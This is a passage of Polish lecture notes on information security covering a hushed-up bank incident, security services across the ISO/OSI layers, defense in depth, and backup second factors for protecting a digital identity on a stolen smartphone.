**Ukrycie śladów:**
Wykładowca zauważa: **"Oczywiście to zostało zrekompensowane szybko przez bank. A jeszcze szybciej, jakbyście państwo teraz wrzucili, zniknęła informacja o tym incydencie. No ale to już PR zadbał o to i ten incydent został wyretuszowany."**

To pokazuje, że:
- Banki mają silną motywację do szybkiego zatuszowania incydentów (by nie stracić zaufania klientów)
- Atakujący mogą to wykorzystać – wiedzą, że bank będzie działał predyktywnie

**Lekcja:**
**"Także atak atakowi nierówny i wektor ataku, jeżeli rozszerzymy poza bezpośredni obszar – bo na klientach klienci tam stracili jakieś 2 miliony złotych. To niewiele."**

Dla banku 2 miliony złotych to koszt operacyjny, który może zostać pokryty. Ale manipulacja kursem akcji przy transakcji wart ej 7 miliardów euro? To zupełnie inna skala.

## ROZSZERZENIE USŁUG Z ZAKRESU BEZPIECZEŃSTWA NA WARSTWY ISO/OSI

**[WSTAW TUTAJ: 0__3_.pdf, page 33 - Rozmieszczenie usług z zakresu bezpieczeństwa na warstwy]**

Wykładowca zakończył część merytoryczną bardzo ważnym przesłaniem dotyczącym **architektury zabezpieczeń**. Na slajdzie 33 widzimy tabelę pokazującą rozmieszczenie różnych usług bezpieczeństwa na poszczególne warstwy modelu ISO/OSI.

**Model ISO/OSI - przypomnienie:**

Model referencyjny ISO/OSI (Open Systems Interconnection) dzieli komunikację sieciową na 7 warstw:
1. **Warstwa fizyczna** - transmisja bitów przez medium fizyczne
2. **Warstwa łącza danych** - ramki, kontrola błędów na poziomie lokalnym
3. **Warstwa sieciowa** - routing, adresacja IP
4. **Warstwa transportowa** - TCP/UDP, niezawodność transmisji
5. **Warstwa sesji** - zarządzanie sesjami komunikacyjnymi
6. **Warstwa prezentacji** - kodowanie, szyfrowanie, kompresja
7. **Warstwa aplikacji** - protokoły aplikacyjne (HTTP, FTP, SMTP, etc.)

**Tabela na slajdzie pokazuje różne usługi bezpieczeństwa i na których warstwach mogą być implementowane:**

| Usługa | Warstwa |
|--------|---------|
| | 1 | 2 | 3 | 4 | 5 | 6 | 7 |
| Uwierzytelnianie tożsamości hosta | - | - | √ | √ | - | - | √ |
| Uwierzytelnianie pochodzenia danych | - | - | √ | √ | - | - | √ |
| Usługi kontroli dostępu | - | - | √ | √ | - | - | √ |
| Poufność trybu połączeniowego | √ | √ | √ | √ | - | √ | √ |
| Poufność trybu bezpołączeniowego | - | √ | √ | √ | - | √ | √ |
| Poufność określonego obszaru systemu | - | - | - | - | - | √ | √ |
| Poufność przepływu danych | √ | - | √ | - | - | - | √ |
| Integralność trybu połączeniowego z odzyskiwaniem | - | - | - | √ | - | - | √ |
| Integralność trybu połączeniowego bez odzyskiwania | - | - | √ | √ | - | - | √ |
| Integralność trybu bezpołączeniowego | - | - | √ | √ | - | - | √ |
| Integralność trybu połączeniowego określonego obszaru systemu | - | - | - | - | - | - | √ |
| Integralność trybu bezpołączeniowego określonego obszaru systemu | - | - | - | - | - | - | √ |
| Niezaprzeczalność pochodzenia | - | - | - | - | - | - | √ |
| Niezaprzeczalność doręczenia | - | - | - | - | - | - | √ |

**Kluczowe przesłanie wykładowcy:**

**"Zapominamy, że mamy do dyspozycji siedem warstw modelu ISO/OSI do tego, żeby wykorzystać w pełni kwestię zabezpieczenia. Najłatwiej oczywiście implementacja usług z zakresu bezpieczeństwa wprowadzana jest na siódmej warstwie modelu ISO/OSI, na warstwie aplikacji."**

Dlaczego na warstwie aplikacji jest najłatwiej?
- Mamy pełną kontrolę nad aplikacją
- Możemy dodawać funkcje bez modyfikacji niższych warstw
- Można zastosować gotowe biblioteki (np. do szyfrowania)
- Nie wymaga zmian w infrastrukturze sieciowej

**Ale:**

**"Ale warto pomyśleć o tym, żeby zabezpieczyć również na warstwach niższych."**

Dlaczego to ważne?

**"Niejednokrotnie zabezpieczenie tylko na jednej warstwie powoduje to, że pojedyncza podatność może powodować incydent."**

**Przykład obrony warstwowej:**

Wyobraźmy sobie aplikację bankową:
1. **Warstwa 7 (aplikacja)** - szyfrowanie end-to-end komunikacji, silna autentykacja, tokeny sesji
2. **Warstwa 6 (prezentacji)** - dodatkowe szyfrowanie danych wrażliwych (np. numerów kart)
3. **Warstwa 4 (transportowa)** - TLS/SSL na poziomie transportu
4. **Warstwa 3 (sieciowa)** - VPN, IPsec, filtrowanie pakietów
5. **Warstwa 2 (łącza)** - 802.1X (autentykacja na poziomie switcha)

Jeśli atakujący przełamie zabezpieczenia na warstwie 7, nadal napotka zabezpieczenia na warstwach 4, 3 i 2.

**Analogia:** To jak zamykanie domu.
- **Tylko warstwa 7:** Zamykasz tylko drzwi wejściowe
- **Obrona warstwowa:** Zamykasz drzwi wejściowe, masz alarm, kraty w oknach, monitoring, psa

Jeśli złodziej przełamie drzwi, nadal musi ominąć alarm, kraty i psa.

**Zalecenie wykładowcy:**

**"Dlatego namawiam zawsze do tego, żebyście się przyjrzeli, jak występuje warstwowy zakres zabezpieczenia."**

To fundamentalne podejście w architekturze bezpieczeństwa nazywa się **"defense in depth"** (obrona w głębi). Polega na tworzeniu wielu warstw zabezpieczeń, tak aby przełamanie jednej nie oznaczało całkowitego kompromisu systemu.

## ZAKOŃCZENIE - PRAKTYCZNE ZAGADNIENIE TOŻSAMOŚCI CYFROWEJ

Na sam koniec wykładu, już po "oficjalnym" zakończeniu, wykładowca zadał studentom pytanie praktyczne, które idealnie podsumowuje całą problematykę omawianą na wykładzie:

**"Wyobraźcie sobie państwo, że macie na smartfonie pełną tożsamość cyfrową i wasz smartfon został skradziony. Jak wygląda procedura? Co się wtedy robi?"**

To pytanie dotyka bardzo aktualnego problemu, ponieważ coraz więcej krajów (w tym Polska) wprowadza możliwość posiadania dokumentów tożsamości w formie cyfrowej na smartfonie (np. mObywatel w Polsce, Apple Wallet w USA).

**Odpowiedzi studentów:**

Student 1: "Przez 'Find My' oznaczam jako skradziony. I jest wtedy zablokowany tak permanentnie przez Apple'a."

To dobra pierwsza reakcja dla użytkowników iPhone. Funkcja "Find My iPhone" pozwala:
- Zlokalizować zgubiony telefon
- Zdalnie zablokować urządzenie
- Wyświetlić wiadomość na ekranie
- Zdalnie usunąć wszystkie dane
- Oznacz yć urządzenie jako skradzione (Activation Lock)

Po oznaczeniu jako skradzione, telefon staje się bezużyteczny dla złodzieja - nie można go aktywować bez znajomości Apple ID i hasła właściciela.

**Pytanie wykładowcy:** "A w przypadku Androida?"

Student: "Też chyba idzie jakoś przez konto z Google aktualnie, nie? Bo się łączy wszystkie konta może chyba w jedno i to jedno główne androidowe konto też można oznaczyć chyba w Google, że urządzenie zostało skradzione."

To prawda, Google ma podobną funkcję "Find My Device" dla urządzeń Android. Działa podobnie jak rozwiązanie Apple.

**Kluczowe pytanie wykładowcy:** "Przez co pan oznacza?"

Student: "To by był menedżer konta."

Wykładowca: "**Przez co oznaczacie, jak panu skradną telefon?**"

Student: "Przez przeglądarkę."

Wykładowca: "**Na czym?**"

Student: "Na komputerze."

Wykładowca: "**A wie pan, jak się zalogować przez komputer?**"

Tu dotarliśmy do sedna problemu!

**Problem autentykacji wieloskładnikowej:**

Większość systemów obecnie wymaga **autentykacji dwuskładnikowej** (2FA - Two-Factor Authentication):
1. **Coś co wiesz** - hasło
2. **Coś co masz** - telefon (kod SMS, aplikacja autentykacyjna, token)

Ale co się dzieje, gdy **"coś co masz" zostanie skradzione?**

Student próbował: "Tak, tylko musi pan podać hasło. Oj, za dużo wiemy."

Wykładowca reaguje: "**A nie prościej by było mieć drugi czynnik, który autoryzuje?**"

To jest właściwe rozwiązanie! **Trzeba mieć backup drugi czynnik autentykacji.**

**Praktyczne rozwiązania:**

1. **Kody backup** - przy konfiguracji 2FA większość serwisów generuje jednorazowe kody backup, które należy:
   - Wydrukować
   - Przechowywać w bezpiecznym miejscu (sejf, u rodziny)
   - NIE przechowywać w telefonie (bo po co?)

2. **Drugi token sprzętowy** - np. YubiKey, który można przechowywać w domu jako backup

3. **Zaufane urządzenie zapasowe** - tablet, stary telefon, cokolwiek co można trzymać w domu

4. **Numer telefonu zaufanej osoby** - niektóre serwisy pozwalają dodać zapasowy numer telefonu

**Studenci wspominają o zegarkach:**

Student: "A ja właśnie chciałem teraz zobaczyć, czy przez zegarek mógłbym to zrobić."

Wykładowca: "Z zegarkami to by było straszne, bo już opcja niektórych zegarków, zwłaszcza firmowych, gdzie nie mogę ustawić godziny bez aplikacji na telefonie."

To pokazuje absurd niektórych rozwiązań - zegarek, który bez telefonu nie może nawet pokazać poprawnej godziny!

Student: "Mogę jeszcze z zegarka go zablokować. Ma pan kartę eSIM w zegarku?"

Wykładowca: "Nie mam, ale jakbym chciał, to mógłbym sobie eSIM-a dodać. Ale jest to takie... zastanawiam się nad tym inwestycją, bo jest to 9 zł miesięcznie, a na studencką kieszeń to są dwa piwa."

Bardzo praktyczne podejście! Wykładowca porównuje koszt zabezpieczenia (9 zł miesięcznie za eSIM w zegarku) z kosztem piwa.

Ale dodaje złoty wniosek: **"No tak, jak pan pomyśli, jak pan zadzwoni na to konto, żeby zablokować, to może pan dojść do tego 9 zł miesięcznie. Jak pan policzy, ile będą kosztowały tabletki na uspokojenie."**

**Analiza kosztów:**
- eSIM w zegarku: 9 zł/miesiąc = 108 zł/rok
- Stres po kradzieży telefonu z dokumentami: bezcenny (a raczej bardzo kosztowny)
- Czas potrzebny na odblokowanie kont, wyrobienie nowych dokumentów: dziesiątki godzin
- Potencjalne straty finansowe: potencjalnie tysiące złotych

**Wnioski końcowe:**

1. **Backup dla 2FA jest niezbędny** - zawsze miej alternatywny sposób uwierzytelnienia
2. **Tożsamość cyfrowa wymaga szczególnej ochrony** - to nie jest tylko "kolejna aplikacja"
3. **Koszt zabezpieczeń to inwestycja, nie wydatek** - 9 zł miesięcznie to niewiele w porównaniu z potencjalnymi stratami
4. **Planuj na wypadek kryzysu** - pytanie nie brzmi "czy stracę telefon", ale "kiedy stracę telefon"

---

## PODSUMOWANIE WYKŁADU

Wykład obejmował niezwykle szeroki zakres tematów związanych z Big Data, bezpieczeństwem informacji i socjotechniką. Kluczowe wątki to:

**1. Big Data i wykorzystanie danych**
- Optymalizacja serwisów internetowych
- Analiza mediów społecznościowych i struktur sieci
- Testowanie produktów przed ich powstaniem
- Monitoring cyklu życia produktów

**2. System podatkowy i e-paragon**
- Jednolity Plik Kontrolny (JPK)
- Krajowy System e-Faktur (KSeF)
- Potencjalne opodatkowanie "sprzedaży danych"
- Walka o dostęp do danych konsumentów

**3. Reklama internetowa i profilowanie**
- Real-Time Bidding (RTB)
- Aukcje reklamowe w 200 milisekund
- Brokerzy danych i ich rola
- Wartość użytkownika jako towaru

**4. Trackery i śledzenie**
- Cookies w HTTP i DNS
- Piksele śledzące (1×1 pixel)
- Trackery na stronach rządowych
- Wywiad gospodarczy oparty na Big Data

**5. Socjotechnika i manipulacja**
- 7 reguł socjotechnicznych
- Przykłady rzeczywistych ataków
- Komunikacja niewerbalna
- Manipulacja emocjonalna przez algorytmy

**6. Czynnik ludzki w bezpieczeństwie**
- Błędy ludzkie (przykład Pana Krzysztofa)
- Podatności psychologiczne pracowników
- Pokemon GO jako narzędzie szpiegowskie
- Rola działu HR w bezpieczeństwie

**7. Przykłady rzeczywistych incydentów**
- Phishing i kradzież tożsamości
- Ataki supply chain (przykład KNF)
- Manipulacje kursem akcji (przykład Santandera)
- Fake strony banków

**8. Architektura bezpieczeństwa**
- Norma ISO/IEC 27001
- Zarządzanie ryzykiem
- Obrona warstwowa (defense in depth)
- Zabezpieczenia na różnych warstwach ISO/OSI

**9. Praktyczne zagadnienia**
- Ochrona tożsamości cyfrowej
- Backup mechanizmów autentykacji
- Koszt vs. wartość zabezpieczeń

Wykład pokazał, że **bezpieczeństwo informacji to nie tylko technologia, ale przede wszystkim ludzie, procesy i świadomość zagrożeń**. W erze Big Data każdy z nas jest jednocześnie źródłem danych, potencjalną ofiarą i potencjalnym wektorem ataku. Tylko kompleksowe podejście, obejmujące technologię, procedury i edukację, może zapewnić odpowiedni poziom bezpieczeństwa.